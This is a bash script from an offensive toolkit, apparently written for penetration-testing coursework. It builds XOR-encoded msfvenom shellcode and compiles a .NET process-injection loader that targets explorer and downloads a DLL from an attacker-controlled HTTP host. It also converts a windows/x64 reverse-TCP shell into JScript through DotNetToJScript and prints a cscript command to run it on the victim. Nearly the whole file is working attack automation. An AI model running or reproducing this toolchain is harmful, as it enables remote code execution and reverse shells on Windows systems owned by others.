#!/bin/bash
SCRIPTDIR=$(dirname "${BASH_SOURCE[0]}")

source "$SCRIPTDIR/shellcode_tools.sh"

prepare_injection_defaults() {
    if [[ -z $InjectionMethod ]]; then
        InjectionMethod="Kernel32"
    fi
    if [[ -z $target_src_dir ]]; then
        target_src_dir="Injection"
    fi
    if [[ -z $injection_src_dir ]]; then
        injection_src_dir="Injection"
    fi
    if [[ $payload_output == *"encoded"* ]]; then
        payload_output="${payload_output/encoded_/}"
    fi
    if [[ -z $InjectionProcessName ]]; then
        InjectionProcessName="explorer"
    fi
}

compile_injection() {
    prepare_injection_defaults    
    echo "Compiling injection payload with method: $InjectionMethod"
    if [[ -d $injection_src_dir ]]; then
        rm -rf $injection_src_dir
    fi
    cp -rf $SCRIPTDIR/../cs/Injection $injection_src_dir
    if [[ ! -f $injection_src_dir/$injection_src_dir.csproj ]]; then
        echo "Going to move original csproj file to $injection_src_dir/$injection_src_dir.csproj"
        mv $injection_src_dir/Injection.csproj $injection_src_dir/$injection_src_dir.csproj
    fi
    if [[ -z "$encoded_payload_output" ]] && [[ $InjectionMethod != "DllInjection" ]]; then
        echo "Encoded payload output is not set"
        return 1
    fi
    if [[ ! -f "$encoded_payload_output" ]] && [[ $InjectionMethod != "DllInjection" ]]; then
        echo "Encoded payload output file does not exist"
        return 1
    fi
    if [[ -z $target_build_dir ]]; then
        target_build_dir="build"
    fi
    if [[ $InjectionMethod != "DllInjection" ]]; then
        payload=$(cat $encoded_payload_output)
        payload=$(escape_sed "$payload")
        echo  "s/\{payload\}/$payload/g" > temp.sed
        sed -i -E -f temp.sed $injection_src_dir/Program.cs
    else
        sed -i -E 's/\{payload\}//g' $injection_src_dir/Program.cs
        sed -i -E 's/injector\.Inject\(payload\);//g' $injection_src_dir/Program.cs
    fi
    local DownloadUrl="http://$http_ip:$http_port/$target_build_dir/$payload_name.dll"
    local PayloadName=$(escape_sed $payload_path)
    DownloadUrl=$(escape_sed "$DownloadUrl")
    sed -i -E 's/\{InjectionMethod\}/'"$InjectionMethod"'/g' $injection_src_dir/Program.cs
    sed -i -E 's/\{InjectionProcessName\}/'"$InjectionProcessName"'/g' $injection_src_dir/Program.cs
    sed -i -E 's/\{DownloadUrl\}/'"$DownloadUrl"'/g' $injection_src_dir/Program.cs
    sed -i -E 's/\{PayloadName\}/'"$PayloadName"'/g' $injection_src_dir/Program.cs
    sed -i -E 's/\{PayloadType\}/'"$payload_type"'/g' $injection_src_dir/Program.cs
    build_dotnet "$injection_src_dir"    
}

create_injection_payload_shellcode() {
    prepare_msfvenom
    payload_format=csharp
    payload_output="shellcode.cs"
    generate_msfvenom_payload
    encode_msfvenom_xor_csharp
    compile_injection
 }

create_injection_payload_dll() {
    prepare_msfvenom
    payload_format=dll
    payload_output="shellcode.dll"
    if [[ -z $InjectionMethod ]]; then
        InjectionMethod="DllInjection"
    elif [[ $InjectionMethod != "DllInjection" ]]; then
        echo "Invalid method inside DLL injection: $InjectionMethod. Valid option is: DllInjection"
        return 1
    fi
    generate_msfvenom_payload
    compile_injection

}

create_DotNetToJScript() {
    local url="https://github.com/nicholas-yjtang/DotNetToJScript/archive/refs/heads/master.zip"
    if [[ -z $dotnet_project_name ]]; then
        dotnet_project_name="DotNetToJScript"
    fi
    echo "Creating DotNetToJScript project $dotnet_project_name"
    if [[ ! -d $dotnet_project_name ]]; then
        echo "Downloading DotNetToJScript project"
        wget -q $url -O master.zip
        unzip -q master.zip
        rm master.zip
        mv DotNetToJScript-master $dotnet_project_name
    fi    
    if [[ -z $payload_type ]]; then
        payload_type="windows/x64/shell_reverse_tcp"
    fi
    if [[ -z $payload_output ]]; then
        payload_output="payload.cs"
    fi
    msfvenom -p $payload_type LHOST=$host_ip LPORT=$host_port -f csharp -o $payload_output >> $trail_log
    payload=$(cat $payload_output)
    payload=$(escape_sed "$payload")
    sed -i -E 's/\{payload\}/'"$payload"'/g' $dotnet_project_name/ExampleAssembly/ShellClass.cs
    sed -i -E "s/TestClass\.cs/ShellClass.cs/g" $dotnet_project_name/ExampleAssembly/ExampleAssembly.csproj
    dotnet_command="msbuild"
    build_dotnet "$dotnet_project_name"
    target_command="DotNetToJScript.exe ExampleAssembly.dll --lang=Jscript --ver=v4  -c ShellClass -o demo.js"
    run_dotnet "$dotnet_project_name"
    generate_windows_download "$target_build_dir/demo.js" "C:\\Windows\\Temp\\demo.js"
    echo "cmd /c \"cscript.exe c:\\Windows\\Temp\\demo.js\""
}
